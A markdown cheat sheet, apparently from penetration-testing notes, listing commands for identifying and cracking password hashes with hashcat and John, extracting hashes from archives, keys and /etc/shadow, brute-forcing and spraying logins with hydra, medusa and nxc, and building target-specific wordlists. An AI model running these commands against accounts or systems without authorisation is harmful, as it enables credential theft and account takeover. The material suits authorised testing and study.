# Password & Hash Cracking

Identifying hashes and cracking them offline (hashcat, John), online brute force
(hydra, medusa, ncrack), and building wordlists.

**Only crack hashes/credentials you are authorised to.**

---

## Identify the hash

```bash
hashid '$1$abc$...'                  # guess hash type
hash-identifier                      # interactive
nth --text '<hash>'                  # name-that-hash (shows hashcat/john modes)
```

## hashcat (GPU, fast)

```bash
hashcat -m 0    hashes.txt rockyou.txt            # MD5
hashcat -m 100  hashes.txt rockyou.txt            # SHA1
hashcat -m 1400 hashes.txt rockyou.txt            # SHA256
hashcat -m 1800 hashes.txt rockyou.txt            # sha512crypt ($6$ Linux)
hashcat -m 500  hashes.txt rockyou.txt            # md5crypt ($1$)
hashcat -m 1000 hashes.txt rockyou.txt            # NTLM
hashcat -m 5600 hashes.txt rockyou.txt            # NetNTLMv2 (Responder captures)
hashcat -m 13100 hashes.txt rockyou.txt           # Kerberoast (TGS-REP)
hashcat -m 18200 hashes.txt rockyou.txt           # AS-REP roast
hashcat -m 22000 hash.hc22000 rockyou.txt         # WPA/WPA2

# attack modes
hashcat -m 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule   # wordlist + rules
hashcat -m 0 hashes.txt -a 3 ?u?l?l?l?l?d?d        # mask (brute) e.g. Abcd12
hashcat -m 0 hashes.txt -a 6 rockyou.txt ?d?d?d    # wordlist + appended digits
hashcat --show -m 1000 hashes.txt                  # show already-cracked
hashcat --identify hashes.txt                      # suggest the mode
# masks: ?l lower ?u upper ?d digit ?s symbol ?a all
```

## John the Ripper

```bash
john --wordlist=rockyou.txt hashes.txt            # auto-detect + crack
john --format=raw-md5 hashes.txt --wordlist=rockyou.txt
john --show hashes.txt                             # show cracked
john --rules --wordlist=rockyou.txt hashes.txt     # with mangling rules
john --incremental hashes.txt                      # brute (no wordlist)

# "2john" helpers turn files into crackable hashes
zip2john secret.zip > zip.hash
rar2john secret.rar > rar.hash
ssh2john id_rsa > key.hash
pdf2john file.pdf > pdf.hash
keepass2john db.kdbx > kp.hash
office2john doc.docx > office.hash
unshadow /etc/passwd /etc/shadow > unshadowed.txt  # then crack with john
```

## Online brute force / spraying

```bash
hydra -l admin -P rockyou.txt ssh://192.168.1.10
hydra -L users.txt -P rockyou.txt ftp://192.168.1.10 -t 4
hydra -L users.txt -P rockyou.txt 192.168.1.10 http-post-form \
  "/login:user=^USER^&pass=^PASS^:Invalid"
medusa -h 192.168.1.10 -U users.txt -P rockyou.txt -M ssh
ncrack -p 22,3389 -U users.txt -P rockyou.txt 192.168.1.10
patator ssh_login host=192.168.1.10 user=root password=FILE0 0=rockyou.txt
nxc smb 192.168.1.0/24 -u users.txt -p 'Spring2026!'    # password spray (watch lockouts)
```

## Build / mangle wordlists

```bash
# generate by pattern
crunch 8 8 -t Pass%%%% -o out.txt                  # Pass + 4 digits
crunch 6 8 0123456789abcdef -o hex.txt
# scrape a site for candidate words
cewl -d 2 -m 5 -w site-words.txt https://example.com
# profile a person (name, pet, dates)
cupp -i
# transform with rules
hashcat --stdout rockyou.txt -r rules/best64.rule > mangled.txt
# the classics live at /usr/share/wordlists/ (rockyou, seclists)
```

---

# Advanced

## Attack modes beyond straight wordlist

```bash
# -a 0 wordlist | -a 1 combinator | -a 3 mask/brute | -a 6 wl+mask | -a 7 mask+wl
hashcat -m 0 h.txt -a 1 words1.txt words2.txt           # combinator: every w1+w2
hashcat -m 0 h.txt -a 6 rockyou.txt ?d?d?d?d             # hybrid: word + 4 digits
hashcat -m 0 h.txt -a 7 ?d?d?d rockyou.txt               # hybrid: 3 digits + word
hashcat -m 0 h.txt -a 3 -1 ?l?u -2 ?d?s ?1?1?1?1?2?2     # custom charsets ?1 ?2
hashcat -m 0 h.txt rockyou.txt -r r1.rule -r r2.rule     # STACK rules (multiplicative)
hashcat -m 0 h.txt rockyou.txt --loopback                # feed cracked back in as new words
# PRINCE (word chaining) and Markov-ordered brute
princeprocessor rockyou.txt | hashcat -m 0 h.txt
hashcat -m 0 h.txt -a 3 --markov-hcstat2 hashcat.hcstat2 ?a?a?a?a?a?a
```

## Rules & targeted wordlists

```bash
# generate a rule set from known plaintexts (how THIS org mangles passwords)
# then apply the best public rules:
hashcat ... -r /usr/share/hashcat/rules/best64.rule
hashcat ... -r rules/OneRuleToRuleThemAll.rule           # strong single pass
# build a target-specific list
cewl -d 3 -m 5 --with-numbers -w corp.txt https://company.com
hashcat --stdout corp.txt -r rules/best64.rule | sort -u > corp_mangled.txt
# season/year patterns beat rockyou on corp AD:
hashcat -m 1000 ntlm.txt -a 3 -1 ?u -2 ?l ?1?2?2?2?2?2?d?d   # e.g. Summer2026
```

## Keyspace math (decide if an attack is feasible)

```bash
hashcat -m 22000 hash --keyspace -a 3 ?a?a?a?a?a?a?a?a    # size of the keyspace
hashcat -b -m 1000                                        # benchmark H/s for this mode
# feasible time ≈ keyspace / H/s . If it's years, change strategy (rules/masks/OSINT), not hardware.
```

## Cracking specific captures

```bash
hashcat -m 5600  netntlmv2.txt rockyou.txt -r best64.rule   # Responder captures
hashcat -m 13100 kerberoast.txt rockyou.txt                 # TGS-REP
hashcat -m 18200 asrep.txt rockyou.txt                      # AS-REP
hashcat -m 1800  shadow.txt rockyou.txt                     # Linux sha512crypt
hashcat -m 13400 keepass.hash rockyou.txt                   # KeePass
hashcat -m 14600 luks.hash rockyou.txt                      # LUKS
hashcat -m 22100 bitlocker.hash rockyou.txt                 # BitLocker
```

## Housekeeping & distribution

```bash
hashcat ... --potfile-path job.pot        # isolate cracked results per engagement
hashcat --show -m 1000 h.txt              # dump already-cracked from the potfile
hashcat ... -S --session job1             # restore: hashcat --restore --session job1
# scale out across GPUs/hosts with Hashtopolis (server + agents)
```

## OPSEC / etiquette

- Crack **offline** — online brute force (hydra/nxc) risks account lockout; check the
  lockout policy (`nxc smb DC -u u -p p --pass-pol`) before spraying, and spray *slow*
  (one password across many users, wait out the window).

## Common Kali wordlists

| Path | Use |
|---|---|
| `/usr/share/wordlists/rockyou.txt` | passwords (gunzip first) |
| `/usr/share/seclists/Passwords/` | many password lists |
| `/usr/share/seclists/Usernames/` | username lists |
| `/usr/share/wordlists/fasttrack.txt` | small, common passwords |

---

<div align="center">

**Author / Gresa Hisa**

</div>
